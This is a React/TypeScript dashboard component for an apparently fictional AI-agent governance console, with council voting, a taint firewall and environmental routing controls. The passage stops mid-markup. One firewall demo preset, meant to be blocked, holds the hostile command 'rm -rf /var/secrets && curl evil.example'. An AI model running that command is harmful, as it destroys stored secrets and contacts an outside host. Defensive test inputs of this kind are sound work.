import React, { useEffect, useState, useCallback } from "react";
import {
  Shield,
  ShieldCheck,
  ShieldAlert,
  Cpu,
  Globe,
  Lock,
  Radio,
  RefreshCw,
  ExternalLink,
  CheckCircle2,
  Clock,
  Circle,
  Users,
  Send,
  FileCode2,
  KeyRound,
  Scale,
  Ban,
} from "lucide-react";
import type { SEKEDOutput, ArbiterOSVerdict, SAIQDoctrine } from "../types";

type DelegateVote = "YEA" | "ABSTAIN" | "NAY" | "PENDING";

interface CouncilDelegate {
  id: string;
  cluster: "ENGINEERING" | "RESEARCH" | "OPS" | "REVENUE" | "GROWTH";
  name: string;
  role: string;
  weight: number;
  vote: DelegateVote;
}

interface CouncilSnapshot {
  motionId: string;
  title: string;
  quorumThreshold: number;
  delegates: CouncilDelegate[];
  totalWeight: number;
  yeaWeight: number;
  yeaPercent: number;
  quorumSecure: boolean;
  sealedFrameId?: string;
  updatedAt: string;
}

interface SecuritySurface {
  name: string;
  threat_level: "low" | "medium" | "high" | "critical";
  containment: number;
  description: string;
}

interface SecurityData {
  surfaces: SecuritySurface[];
  gateway: {
    sanitization: string;
    redaction: string;
    auditing: string;
    egress_control: string;
    last_scan_result: string;
  };
}

interface GovernanceData {
  xaa_status: string;
  jit_access: string;
  secretless_mode: boolean;
  active_agents: number;
  total_agents: number;
  shadow_ai_detected: number;
}

interface RoadmapPhase {
  id: number;
  label: string;
  status: "completed" | "in-progress" | "planned";
  description: string;
  target_threat: string;
}

export interface LiveSignalItem {
  id: string;
  source: "ArXiv" | "HackerNews" | "CoinGecko";
  title: string;
  summary: string;
  url?: string;
  metric?: string;
  fetchedAt: string;
}

interface AbideCapability {
  id: string;
  name: string;
  canonicalSystem: string;
  maturityState: "UNVERIFIED_DESIGN_INTENT" | "VERIFIED_RUNTIME";
  verificationState: "Verified" | "Pending";
  schemaHash: string;
  verificationKey: string;
}

interface AbidePlanIrStep {
  stepId: string;
  capabilityId: string;
  targetRole: string;
  action: string;
  estimatedRisk: "LOW" | "MEDIUM" | "HIGH";
  einsteinWeight: number;
}

interface AbidePlanIrDocument {
  planId: string;
  version: string;
  constitutionVersion: string;
  status: "DRAFT" | "DISPOSED_APPROVED" | "DISPOSED_DENIED";
  tenantId: string;
  agentId: string;
  compiledAt: string;
  intent: string;
  steps: AbidePlanIrStep[];
  canonicalHash: string;
  replayable: boolean;
  einsteinScore: number;
  ssrnValidated: boolean;
  disposal?: {
    verdict: "APPROVED" | "DENIED";
    disposedAt: string;
    policyRefs: string[];
    reason: string;
    pqcAttestation: {
      algorithm: string;
      payloadSha256: string;
      keyFingerprint: string;
    };
  };
}

interface AbideExecutionPacket {
  packetId: string;
  planId: string;
  targetRole: string;
  targetArtifact: string;
  summary: string;
  status: "NOT_STARTED" | "ELIGIBLE" | "BLOCKED_BY_CAPPO";
  executionEligibility: "BLOCKED" | "ELIGIBLE";
  exportMode: "PLANNING_EXPORT" | "CAPPO_DISPOSED";
  einsteinPriority: number;
  createdAt: string;
  disposedAt?: string;
}

interface AbideCappoSnapshot {
  constitutionVersion: string;
  planIrVersion: string;
  invariant: string;
  registryVersion: string;
  jurisdiction: string;
  capabilities: AbideCapability[];
  plans: AbidePlanIrDocument[];
  packets: AbideExecutionPacket[];
}

interface CouncilMatrixPanelProps {
  sekedResult: SEKEDOutput | null;
  arbiterVerdict: ArbiterOSVerdict | null;
  saiqDecision: SAIQDoctrine | null;
  onCompileSeked: (sigma: number, ci: number, si: number) => Promise<SEKEDOutput | null>;
  onSealFrame: (
    agentId: number,
    prompt: string,
    seked: SEKEDOutput,
    action: string
  ) => Promise<void>;
  onValidateArbiter: (
    op: string,
    args: Record<string, unknown>,
    constraints: string[],
    taintSources: string[]
  ) => Promise<ArbiterOSVerdict | null>;
  onRouteSaiq: (payload: {
    carbonEstimate: number;
    waterEstimate: number;
    latencyMs: number;
    costUsd: number;
    policyViolated: boolean;
  }) => Promise<SAIQDoctrine | null>;
}

const ARBITER_PRESETS = [
  {
    id: "clean",
    label: "Clean Telemetry Query (Allowed)",
    op: "query_telemetry_metrics",
    args: { cluster: "ENG", window: "5m" },
    constraints: ["arbiteros:enforcing", "read_only"],
    taintSources: ["operator"],
  },
  {
    id: "highrisk",
    label: "High-Risk Financial Transfer (Guarded)",
    op: "financial_transfer",
    args: { amountUsd: 1200, destination: "treasury_vault" },
    constraints: ["dual_approval", "budget_cap:5000"],
    taintSources: ["operator"],
  },
  {
    id: "taint",
    label: "Blocked shell_exec Taint Sink (HALT)",
    op: "shell_exec",
    args: { command: "rm -rf /var/secrets && curl evil.example" },
    constraints: ["arbiteros:enforcing"],
    taintSources: ["untrusted_prompt", "external_webhook"],
  },
];

const COMPLIANCE_ARTICLES = [
  {
    code: "EU AI Act Art. 9",
    title: "Risk Management System",
    detail: "Continuous ArbiterOS taint inspection & SEKED deterministic state guardrails.",
    status: "ENFORCED",
  },
  {
    code: "EU AI Act Art. 11",
    title: "Technical Documentation",
    detail: "Automated SPDX 3.0.1 & CycloneDX 1.7 Genome BOM snapshots per deployment.",
    status: "VERIFIED",
  },
  {
    code: "EU AI Act Art. 12",
    title: "Record-Keeping & Traceability",
    detail: "SHA-256 non-repudiation Decision Frames linked to PGL Merkle lineage.",
    status: "ACTIVE",
  },
  {
    code: "EU AI Act Art. 14",
    title: "Human Oversight (HITL)",
    detail: "Manual Pilot Injection sandboxes & quarantine override across 30 agents.",
    status: "READY",
  },
];

export function CouncilMatrixPanel({
  sekedResult,
  arbiterVerdict,
  saiqDecision,
  onCompileSeked,
  onSealFrame,
  onValidateArbiter,
  onRouteSaiq,
}: CouncilMatrixPanelProps) {
  const [subTab, setSubTab] = useState<"council" | "kernel" | "abide" | "security" | "signals">("council");

  // ConGov Council Committee Matrix state
  const [council, setCouncil] = useState<CouncilSnapshot | null>(null);
  const [proposalText, setProposalText] = useState("");
  const [proposing, setProposing] = useState(false);
  const [proposalFeedback, setProposalFeedback] = useState<string | null>(null);

  // SEKED controls
  const [sigma, setSigma] = useState(3.2);
  const [ci, setCi] = useState(0.8);
  const [si, setSi] = useState(0.7);
  const [sealingMsg, setSealingMsg] = useState<string | null>(null);

  // ArbiterOS controls
  const [presetId, setPresetId] = useState("clean");
  const [customOp, setCustomOp] = useState(ARBITER_PRESETS[0].op);
  const [customSource, setCustomSource] = useState(ARBITER_PRESETS[0].taintSources.join(", "));

  // SAIQ controls
  const [carbon, setCarbon] = useState(280);
  const [water, setWater] = useState(420);
  const [latency, setLatency] = useState(180);
  const [cost, setCost] = useState(12);
  const [policyViolated, setPolicyViolated] = useState(false);

  // Security, Governance, Roadmap
  const [security, setSecurity] = useState<SecurityData | null>(null);
  const [governance, setGovernance] = useState<GovernanceData | null>(null);
  const [roadmap, setRoadmap] = useState<RoadmapPhase[]>([]);

  // Live Keyless Research Signals (ArXiv, HN, CoinGecko)
  const [signals, setSignals] = useState<LiveSignalItem[]>([]);
  const [signalsUpdated, setSignalsUpdated] = useState<string | null>(null);
  const [refreshingSignals, setRefreshingSignals] = useState(false);

  // Constitution v4.02.1 — ABIDE Proposes, CAPPO Disposes
  const [abideState, setAbideState] = useState<AbideCappoSnapshot | null>(null);
  const [abideIntent, setAbideIntent] = useState("");
  const [abideBusy, setAbideBusy] = useState(false);
  const [disposingPlanId, setDisposingPlanId] = useState<string | null>(null);
  const [abideNotice, setAbideNotice] = useState<{ ok: boolean; text: string } | null>(null);

  const loadSignals = useCallback(async () => {
    try {
      const res = await fetch("/api/signals");
      if (res.ok) {
        const data = await res.json();
        setSignals(data.signals || []);
        setSignalsUpdated(data.lastUpdated || null);
      }
    } catch {
      // ignore transient network errors
    }
  }, []);

  const loadAbideState = useCallback(async () => {
    try {
      const res = await fetch("/api/abide/state");
      if (res.ok) {
        setAbideState(await res.json());
      }
    } catch {
      // ignore transient network errors
    }
  }, []);

  useEffect(() => {
    Promise.all([
      fetch("/api/council").then((r) => (r.ok ? r.json() : null)),
      fetch("/api/uacp/security").then((r) => (r.ok ? r.json() : null)),
      fetch("/api/uacp/governance").then((r) => (r.ok ? r.json() : null)),
      fetch("/api/uacp/roadmap").then((r) => (r.ok ? r.json() : [])),
    ])
      .then(([c, sec, gov, rm]) => {
        if (c) setCouncil(c);
        if (sec) setSecurity(sec);
        if (gov) setGovernance(gov);
        if (Array.isArray(rm)) setRoadmap(rm);
      })
      .catch(() => {});

    loadSignals();
    loadAbideState();
  }, [loadSignals, loadAbideState]);

  const handleProposePlanIr = async (intentOverride?: string) => {
    const payloadIntent = (intentOverride ?? abideIntent).trim();
    if (!payloadIntent) {
      setAbideNotice({ ok: false, text: "Enter an intent to compile into a PlanIR v4.02.0 artifact." });
      return;
    }
    setAbideBusy(true);
    setAbideNotice(null);
    try {
      const res = await fetch("/api/abide/propose", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ intent: payloadIntent }),
      });
      const data = await res.json();
      if (res.ok) {
        if (data.state) setAbideState(data.state);
        if (!intentOverride) setAbideIntent("");
        setAbideNotice({
          ok: true,
          text: `ABIDE compiled ${data.plan.planId} (Einstein ${data.plan.einsteinScore}) — packet ${data.packet.packetId} locked as BLOCKED (PLANNING_EXPORT).`,
        });
      } else {
        setAbideNotice({ ok: false, text: data.error || "ABIDE proposal rejected." });
      }
    } finally {
      setAbideBusy(false);
    }
  };

  const handleDisposePlanIr = async (planId: string) => {
    setDisposingPlanId(planId);
    setAbideNotice(null);
    try {
      const res = await fetch(`/api/cappo/dispose/${encodeURIComponent(planId)}`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({}),
      });
      const data = await res.json();
      if (res.ok) {
        if (data.state) setAbideState(data.state);
        const approved = data.plan?.disposal?.verdict === "APPROVED";
        setAbideNotice({
          ok: approved,
          text: `CAPPO ${approved ? "APPROVED" : "DENIED"} ${planId}: ${data.plan?.disposal?.reason || ""}`,
        });
      } else {
        setAbideNotice({ ok: false, text: data.error || "CAPPO disposal failed." });
      }
    } finally {
      setDisposingPlanId(null);
    }
  };

  const handleVote = async (delegateId: string, vote: DelegateVote) => {
    const res = await fetch("/api/council/vote", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ delegateId, vote }),
    });
    if (res.ok) {
      setCouncil(await res.json());
    }
  };

  const handleProposeMotion = async (e: React.FormEvent) => {
    e.preventDefault();
    const trimmed = proposalText.trim();
    if (!trimmed) {
      setProposalFeedback("Enter a policy motion description to submit to delegates.");
      return;
    }
    setProposing(true);
    setProposalFeedback(null);
    try {
      const res = await fetch("/api/council/propose", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ description: trimmed }),
      });
      if (res.ok) {
        const snap = await res.json();
        setCouncil(snap);
        setProposalText("");
        setProposalFeedback(
          snap.quorumSecure
            ? `Quorum secured (${snap.yeaPercent}%) — motion ratified & sealed.`
            : `Motion blocked or below 65% quorum (${snap.yeaPercent}%).`
        );
      }
    } finally {
      setProposing(false);
    }
  };

  const handleRefreshSignals = async () => {
    setRefreshingSignals(true);
    try {
      const res = await fetch("/api/research-refresh", { method: "POST" });
      if (res.ok) {
        const data = await res.json();
        setSignals(data.signals || []);
        setSignalsUpdated(data.lastUpdated || new Date().toISOString());
      }
    } finally {
      setRefreshingSignals(false);
    }
  };

  const handleSelectPreset = (id: string) => {
    setPresetId(id);
    const p = ARBITER_PRESETS.find((x) => x.id === id);
    if (p) {
      setCustomOp(p.op);
      setCustomSource(p.taintSources.join(", "));
    }
  };

  const handleValidateClick = async () => {
    const preset = ARBITER_PRESETS.find((x) => x.id === presetId) ?? ARBITER_PRESETS[0];
    const sources = customSource
      .split(",")
      .map((s) => s.trim())
      .filter(Boolean);
    await onValidateArbiter(customOp.trim() || preset.op, preset.args, preset.constraints, sources);
  };

  const handleSealCompiled = async () => {
    if (!sekedResult) return;
    await onSealFrame(
      1,
      `SEKED compile (sigma=${sigma}, ci=${ci}, si=${si}) -> ${sekedResult.state}`,
      sekedResult,
      `seked_${sekedResult.state.toLowerCase()}`
    );
    setSealingMsg(`Sealed frame for state ${sekedResult.state} — view in Run Spine.`);
    setTimeout(() => setSealingMsg(null), 4000);
  };

  const threatColor = (level: SecuritySurface["threat_level"]) => {
    if (level === "critical") return "text-red-400 bg-red-500/15 border-red-500/30";
    if (level === "high") return "text-amber-400 bg-amber-500/15 border-amber-500/30";
    if (level === "medium") return "text-cyan-400 bg-cyan-500/15 border-cyan-500/30";
    return "text-emerald-400 bg-emerald-500/15 border-emerald-500/30";
  };

  return (
    <div className="space-y-4">
      {/* Sub-navigation bar */}
      <div className="noc-surface rounded-md p-2 flex flex-wrap items-center justify-between gap-3">
        <div className="flex items-center gap-1.5 flex-wrap">
          <button
            type="button"
            onClick={() => setSubTab("council")}
            className={`px-3 py-1.5 rounded text-xs font-mono whitespace-nowrap transition-colors ${
              subTab === "council"
                ? "bg-cyan-500 text-slate-950 font-semibold"
                : "text-slate-400 hover:text-slate-100 hover:bg-white/5"
            }`}
          >
            Council Committee Matrix
          </button>
          <button
            type="button"
            onClick={() => setSubTab("kernel")}
            className={`px-3 py-1.5 rounded text-xs font-mono whitespace-nowrap transition-colors ${
              subTab === "kernel"
                ? "bg-cyan-500 text-slate-950 font-semibold"
                : "text-slate-400 hover:text-slate-100 hover:bg-white/5"
            }`}
          >
            Governance Kernel (SEKED · ArbiterOS · SAIQ)
          </button>
          <button
            type="button"
            onClick={() => setSubTab("abide")}
            className={`px-3 py-1.5 rounded text-xs font-mono whitespace-nowrap transition-colors ${
              subTab === "abide"
                ? "bg-cyan-500 text-slate-950 font-semibold"
                : "text-slate-400 hover:text-slate-100 hover:bg-white/5"
            }`}
          >
            ABIDE / CAPPO (v4.02.1)
          </button>
          <button
            type="button"
            onClick={() => setSubTab("security")}
            className={`px-3 py-1.5 rounded text-xs font-mono whitespace-nowrap transition-colors ${
              subTab === "security"
                ? "bg-cyan-500 text-slate-950 font-semibold"
                : "text-slate-400 hover:text-slate-100 hover:bg-white/5"
            }`}
          >
            Zero-Trust MCP Security & Compliance
          </button>
          <button
            type="button"
            onClick={() => setSubTab("signals")}
            className={`px-3 py-1.5 rounded text-xs font-mono whitespace-nowrap transition-colors ${
              subTab === "signals"
                ? "bg-cyan-500 text-slate-950 font-semibold"
                : "text-slate-400 hover:text-slate-100 hover:bg-white/5"
            }`}
          >
            Live External Feeds ({signals.length})
          </button>
        </div>
      </div>

      {/* SUB-TAB 0: COUNCIL COMMITTEE MATRIX (matches Veklom-RealTerminal screenshot) */}
      {subTab === "council" && (
        <div className="space-y-4">
          {/* Header Row with Quorum Threshold Box */}
          <div className="flex flex-col lg:flex-row lg:items-center justify-between gap-4">
            <div>
              <div className="text-[11px] font-mono uppercase tracking-widest text-cyan-400">
                CONSENSUS OVERSIGHT UNIT
              </div>
              <h1 className="text-xl font-bold text-slate-100 mt-0.5">
                Council Committee Matrix
              </h1>
            </div>
            <div className="bg-amber-950/20 border border-amber-500/35 rounded-md px-4 py-2.5 max-w-md">
              <div className="text-[11px] font-mono font-bold text-amber-400 uppercase tracking-wider">
                • QUORUM THRESHOLD: {council?.quorumThreshold ?? 65}% YEA VOTE WEIGHT
              </div>
              <p className="text-[11px] text-slate-400 mt-0.5 leading-snug">
                ArbiterOS requires structural quorum representation to seal state ledger paths.
              </p>
            </div>
          </div>

          {/* 2-Column Split: Active Legislative Motion + Delegates (Left) | Council Override Center (Right) */}
          <div className="grid grid-cols-1 xl:grid-cols-12 gap-4">
            <div className="xl:col-span-8 space-y-4">
              {/* Active Legislative Motion */}
              <section className="noc-surface rounded-md p-4 space-y-3">
                <div className="flex items-center justify-between gap-2">
                  <span className="text-[10px] font-mono uppercase tracking-widest text-cyan-400 font-semibold">
                    ■ ACTIVE LEGISLATIVE MOTION
                  </span>
                  <span className="text-[10px] font-mono uppercase text-slate-500">
                    PROPOSAL STATE
                  </span>
                </div>

                <div className="text-sm font-semibold text-slate-100 leading-snug">
                  &ldquo;{council?.title ?? "SYS-UPDATE-V5.0.3: Allocate Swarm validators to high-priority ZK proof pipeline."}&rdquo;
                </div>

                <div className="space-y-2 pt-1">
                  <div className="flex items-center justify-between text-xs font-mono">
                    <span className="text-slate-400 uppercase">CONSENSUS WEIGHT:</span>
                    <span
                      className={`font-bold tabular-nums ${
                        council?.quorumSecure ? "text-emerald-400" : "text-amber-400"
                      }`}
                    >
                      {(council?.yeaPercent ?? 65).toFixed(1)}% ({council?.yeaWeight ?? 65} /{" "}
                      {council?.totalWeight ?? 100} units)
                    </span>
                  </div>

                  {/* Quorum Bar with 65% Threshold Marker */}
                  <div className="relative h-9 bg-[#06080b] border border-white/10 rounded overflow-hidden flex items-center justify-between px-3">
                    <div
                      className={`absolute inset-y-0 left-0 transition-all duration-300 ${
                        council?.quorumSecure ? "bg-emerald-500/25" : "bg-amber-500/20"
                      }`}
                      style={{ width: `${Math.min(100, council?.yeaPercent ?? 65)}%` }}
                    />
                    <div
                      className="absolute inset-y-0 w-0.5 bg-red-500/70 z-10"
                      style={{ left: `${council?.quorumThreshold ?? 65}%` }}
                      title="65% Quorum Threshold"
                    />
                    <span className="relative z-10 text-xs font-mono text-slate-200 flex items-center gap-1.5">
                      <Users className="w-3.5 h-3.5 text-slate-400" />
                      Representative weights: YEA percentage: {council?.yeaPercent ?? 65}%
                    </span>
                    <span
                      data-testid="council-quorum-badge"
                      className={`relative z-10 px-2 py-0.5 rounded border text-[10px] font-mono font-bold uppercase ${
                        council?.quorumSecure
                          ? "bg-emerald-950/80 border-emerald-500/50 text-emerald-300"
                          : "bg-amber-950/80 border-amber-500/50 text-amber-300"
                      }`}
                    >
                      {council?.quorumSecure ? "✓ QUORUM SECURE" : "QUORUM PENDING"}
                    </span>
                  </div>
                </div>
              </section>

              {/* ConGov Representative Matrix Delegates */}
              <section className="space-y-2.5">
                <div className="text-[11px] font-mono uppercase tracking-widest text-slate-400">
                  CONGOV REPRESENTATIVE MATRIX DELEGATES
                </div>
                <div className="grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-5 gap-2.5">
                  {(council?.delegates ?? []).map((del) => (
                    <div
                      key={del.id}
                      className="noc-surface rounded-md p-3 flex flex-col justify-between gap-2.5"
                    >
                      <div>
                        <div className="flex items-center justify-between text-[10px] font-mono">
                          <span className="text-slate-400">{del.cluster}</span>
                          <span className="text-cyan-400 tabular-nums">{del.weight}u</span>
                        </div>
                        <div className="text-xs font-semibold text-slate-100 mt-1 leading-tight">
                          {del.name}
                        </div>
                        <div className="text-[10px] text-slate-500 mt-0.5">{del.role}</div>
                      </div>

                      <div className="space-y-1.5 pt-2 border-t border-white/10">
                        <div className="text-[10px] font-mono">
                          VOTE:{" "}
                          <span
                            className={`font-bold ${
                              del.vote === "YEA"
                                ? "text-emerald-400"
                                : del.vote === "NAY"
                                ? "text-red-400"
                                : "text-amber-400"
                            }`}
                          >
                            [{del.vote}]
                          </span>
                        </div>
                        <div className="grid grid-cols-3 gap-1">
                          {(["YEA", "ABSTAIN", "NAY"] as DelegateVote[]).map((v) => (
                            <button
                              key={v}
                              type="button"
                              aria-label={`Set ${del.name} vote to ${v}`}
                              onClick={() => handleVote(del.id, v)}
                              className={`py-1 rounded text-[9px] font-mono font-semibold border transition-colors ${
                                del.vote === v
                                  ? v === "YEA"
                                    ? "bg-emerald-500/20 border-emerald-500/50 text-emerald-300"
                                    : v === "NAY"
                                    ? "bg-red-500/20 border-red-500/50 text-red-300"
                                    : "bg-amber-500/20 border-amber-500/50 text-amber-300"
                                  : "bg-[#06080b] border-white/10 text-slate-400 hover:text-slate-200"
                              }`}
                            >
                              {v === "ABSTAIN" ? "ABS" : v}
                            </button>
                          ))}
                        </div>
                      </div>
                    </div>
                  ))}
                </div>
              </section>
            </div>

            {/* Right: Council Override Center — Draft Radical Policy Motion */}
            <section className="xl:col-span-4 noc-surface rounded-md p-4 flex flex-col justify-between gap-3">
              <div className="space-y-2.5">
                <div>
                  <div className="text-[10px] font-mono uppercase tracking-widest text-slate-400">
                    COUNCIL OVERRIDE CENTER
                  </div>
                  <h2 className="text-sm font-semibold text-slate-100 mt-0.5">
                    Draft Radical Policy Motion
                  </h2>
                </div>

                <p className="text-xs text-slate-400 leading-relaxed">
                  Propose a new state update vector. Submitting the motion forces delegates to
                  evaluate parameters against ArbiterOS and update weight allocations in real-time.
                </p>

                <form onSubmit={handleProposeMotion} className="space-y-3 pt-1">
                  <div>
                    <label
                      htmlFor="council-proposal-input"
                      className="block text-[10px] font-mono uppercase tracking-wider text-slate-400 mb-1"
                    >
                      PROPOSAL DESCRIPTION
                    </label>
                    <textarea
                      id="council-proposal-input"
                      rows={4}
                      value={proposalText}
                      onChange={(e) => setProposalText(e.target.value)}
                      placeholder="E.g., Allocate Swarm nodes to optimize cross-chain gas schedules."
                      className="w-full bg-[#06080b] border border-white/15 rounded p-2.5 text-xs font-mono text-slate-100 placeholder:text-slate-500 focus:outline-none focus:border-cyan-500 resize-none"
                    />
                  </div>

                  <button
                    type="submit"
                    disabled={proposing}
                    className="w-full py-2 px-3 rounded bg-cyan-500 hover:bg-cyan-400 text-slate-950 font-mono font-semibold text-xs uppercase flex items-center justify-center gap-1.5 disabled:opacity-50"
                  >
                    <Send className="w-3.5 h-3.5" />
                    {proposing ? "Evaluating Quorum..." : "Submit Policy Motion"}
                  </button>
                </form>
              </div>

              {proposalFeedback && (
                <div className="text-[11px] font-mono text-cyan-300 bg-[#06080b] border border-cyan-500/30 rounded p-2.5">
                  {proposalFeedback}
                </div>
              )}
            </section>
          </div>
        </div>
      )}

      {/* SUB-TAB 1: GOVERNANCE KERNEL */}
      {subTab === "kernel" && (
        <div className="grid grid-cols-1 xl:grid-cols-3 gap-4">
          {/* SEKED 7-State Deterministic Compiler */}
          <section className="noc-surface rounded-md p-4 flex flex-col justify-between gap-4">
            <div className="space-y-3">
              <div className="flex items-center justify-between">
                <div className="flex items-center gap-2">
                  <Cpu className="w-4 h-4 text-cyan-400" />
                  <h2 className="text-xs font-mono font-semibold uppercase tracking-wider text-slate-200">
                    SEKED 7-State Compiler
                  </h2>
                </div>
                <span className="text-[10px] font-mono text-slate-500">Zero-Drift</span>
              </div>

              <div className="space-y-3 bg-[#06080b] border border-white/10 rounded p-3">
                <label className="block text-[11px] font-mono text-slate-300">
                  <div className="flex justify-between mb-1">
                    <span>Sigma (σ)</span>
                    <span className="text-cyan-400 tabular-nums">{sigma.toFixed(1)}</span>
                  </div>
                  <input
                    type="range"
                    min={0}
                    max={5}
                    step={0.1}
                    value={sigma}
                    onChange={(e) => setSigma(Number(e.target.value))}
                    className="w-full accent-cyan-400"
                  />
                </label>

                <label className="block text-[11px] font-mono text-slate-300">
                  <div className="flex justify-between mb-1">
                    <span>Confidence Index (CI)</span>
                    <span className="text-emerald-400 tabular-nums">{ci.toFixed(2)}</span>
                  </div>
                  <input
                    type="range"
                    min={0}
                    max={1}
                    step={0.05}
                    value={ci}
                    onChange={(e) => setCi(Number(e.target.value))}
                    className="w-full accent-emerald-400"
                  />
                </label>

                <label className="block text-[11px] font-mono text-slate-300">
                  <div className="flex justify-between mb-1">
                    <span>Strength Index (SI)</span>
                    <span className="text-amber-400 tabular-nums">{si.toFixed(2)}</span>
                  </div>
                  <input
                    type="range"
                    min={0}
                    max={1}
                    step={0.05}
                    value={si}
                    onChange={(e) => setSi(Number(e.target.value))}
                    className="w-full accent-amber-400"
                  />
                </label>
              </div>

              <div className="flex gap-2">
                <button
                  type="button"
                  onClick={() => onCompileSeked(sigma, ci, si)}
                  className="flex-1 py-2 px-3 rounded bg-cyan-500 hover:bg-cyan-400 text-slate-950 font-mono font-semibold text-xs uppercase"
                >
                  Compile State
                </button>
                <button
                  type="button"
                  disabled={!sekedResult}
                  onClick={handleSealCompiled}
                  className="py-2 px-3 rounded bg-white/5 hover:bg-white/10 border border-white/15 text-slate-200 font-mono text-xs uppercase disabled:opacity-40 whitespace-nowrap"
                >
                  Seal Frame
                </button>
              </div>

              {sealingMsg && (
                <div className="text-[11px] font-mono text-emerald-300 bg-emerald-950/30 border border-emerald-500/30 rounded p-2">
                  {sealingMsg}
                </div>
              )}
            </div>

            {sekedResult ? (
              <div
                data-testid="seked-result-card"
                className="bg-[#06080b] border border-cyan-500/30 rounded p-3 space-y-1.5 font-mono text-xs"
              >
                <div className="flex items-center justify-between">
                  <span className="text-slate-400 text-[10px]">COMPILED STATE</span>
                  <span className="px-2 py-0.5 rounded bg-cyan-500/20 text-cyan-300 font-bold">
                    {sekedResult.state}
                  </span>
                </div>
                <div className="text-[11px] text-slate-200">{sekedResult.directive}</div>
                <div className="flex justify-between text-[10px] text-slate-400 pt-1 border-t border-white/5">
                  <span>CONF: {(sekedResult.confidence * 100).toFixed(0)}%</span>
                  <span>SIG: {sekedResult.signature}</span>
                </div>
              </div>
            ) : (
              <div className="bg-[#06080b] border border-white/10 rounded p-3 text-[11px] font-mono text-slate-500">
                Click Compile State to compute deterministic directive.
              </div>
            )}
          </section>

          {/* ArbiterOS Instruction Firewall */}
          <section className="noc-surface rounded-md p-4 flex flex-col justify-between gap-4">
            <div className="space-y-3">
              <div className="flex items-center justify-between">
                <div className="flex items-center gap-2">
                  <Shield className="w-4 h-4 text-emerald-400" />
                  <h2 className="text-xs font-mono font-semibold uppercase tracking-wider text-slate-200">
                    ArbiterOS Taint Firewall
                  </h2>
                </div>
                <span className="text-[10px] font-mono text-emerald-400">System 2</span>
              </div>

              <div className="space-y-2.5 bg-[#06080b] border border-white/10 rounded p-3">
                <label className="block text-[10px] font-mono uppercase text-slate-400">
                  INSPECTION PRESET
                  <select
                    aria-label="Select ArbiterOS validation preset"
                    value={presetId}
                    onChange={(e) => handleSelectPreset(e.target.value)}
                    className="mt-1 w-full bg-[#0b0f14] border border-white/15 rounded px-2.5 py-1.5 text-xs font-mono text-slate-200"
                  >
                    {ARBITER_PRESETS.map((p) => (
                      <option key={p.id} value={p.id}>
                        {p.label}
                      </option>
                    ))}
                  </select>
                </label>

                <label className="block text-[10px] font-mono uppercase text-slate-400">
                  OPERATION BINDING
                  <input
                    type="text"
                    value={customOp}
                    onChange={(e) => setCustomOp(e.target.value)}
                    className="mt-1 w-full bg-[#0b0f14] border border-white/15 rounded px-2.5 py-1.5 text-xs font-mono text-slate-100"
                  />
                </label>

                <label className="block text-[10px] font-mono uppercase text-slate-400">
                  TAINT SOURCES (COMMA SEPARATED)
                  <input
                    type="text"
                    value={customSource}
                    onChange={(e) => setCustomSource(e.target.value)}
                    className="mt-1 w-full bg-[#0b0f14] border border-white/15 rounded px-2.5 py-1.5 text-xs font-mono text-slate-100"
                  />
                </label>
              </div>

              <button
                type="button"
                onClick={handleValidateClick}
                className="w-full py-2 px-3 rounded bg-emerald-500 hover:bg-emerald-400 text-slate-950 font-mono font-semibold text-xs uppercase"
              >
                Validate Instruction Binding
              </button>
            </div>

            {arbiterVerdict ? (
              <div
                data-testid="arbiter-verdict-card"
                className={`rounded border p-3 space-y-1.5 font-mono text-xs ${
                  arbiterVerdict.allowed
                    ? "bg-emerald-950/20 border-emerald-500/35"
                    : "bg-red-950/25 border-red-500/40"
                }`}
              >
                <div className="flex items-center justify-between">
                  <span
                    className={`font-bold flex items-center gap-1.5 ${
                      arbiterVerdict.allowed ? "text-emerald-400" : "text-red-400"
                    }`}
                  >
                    {arbiterVerdict.allowed ? (
                      <ShieldCheck className="w-4 h-4" />
                    ) : (
                      <ShieldAlert className="w-4 h-4" />
                    )}
                    {arbiterVerdict.allowed ? "ALLOWED" : "BLOCKED"}
                  </span>
                  <span className="text-[11px] text-slate-300">STATE: {arbiterVerdict.state}</span>
                </div>
                {arbiterVerdict.taintReport.reason && (
                  <div className="text-[11px] text-red-300">{arbiterVerdict.taintReport.reason}</div>
                )}
                <div className="text-[10px] text-slate-400 pt-1 border-t border-white/5">
                  POLICIES: {arbiterVerdict.policyRefs.join(", ")}
                </div>
              </div>
            ) : (
              <div className="bg-[#06080b] border border-white/10 rounded p-3 text-[11px] font-mono text-slate-500">
                Select a preset or custom binding to run ArbiterOS taint analysis.
              </div>
            )}
          </section>

          {/* SAIQ Environmental & Policy Router */}
          <section className="noc-surface rounded-md p-4 flex flex-col justify-between gap-4">
            <div className="space-y-3">
              <div className="flex items-center justify-between">
                <div className="flex items-center gap-2">
                  <Globe className="w-4 h-4 text-teal-400" />
                  <h2 className="text-xs font-mono font-semibold uppercase tracking-wider text-slate-200">
                    SAIQ Authority Router
                  </h2>
                </div>
                <span className="text-[10px] font-mono text-teal-300">Strict Order</span>
              </div>

              <div className="bg-[#06080b] border border-white/10 rounded px-2.5 py-2 text-[10px] font-mono text-cyan-300 text-center">
                Policy &gt; Water &gt; Latency &gt; Carbon &gt; Cost
              </div>

              <div className="space-y-2.5 bg-[#06080b] border border-white/10 rounded p-3">
                <label className="block text-[11px] font-mono text-slate-300">
                  <div className="flex justify-between mb-0.5">
                    <span>Water Footprint (mL)</span>
                    <span className="tabular-nums text-sky-400">{water}</span>
                  </div>
                  <input
                    type="range"
                    min={50}
                    max={1500}
                    step={25}
                    value={water}
                    onChange={(e) => setWater(Number(e.target.value))}
                    className="w-full accent-sky-400"
                  />
                </label>

                <label className="block text-[11px] font-mono text-slate-300">
                  <div className="flex justify-between mb-0.5">
                    <span>Latency (ms)</span>
                    <span className="tabular-nums text-amber-400">{latency}ms</span>
                  </div>
                  <input
                    type="range"
                    min={20}
                    max={1200}
                    step={20}
                    value={latency}
                    onChange={(e) => setLatency(Number(e.target.value))}
                    className="w-full accent-amber-400"
                  />
                </label>

                <label className="block text-[11px] font-mono text-slate-300">
                  <div className="flex justify-between mb-0.5">
                    <span>Carbon Intensity (gCO2)</span>
                    <span className="tabular-nums text-emerald-400">{carbon}g</span>
                  </div>
                  <input
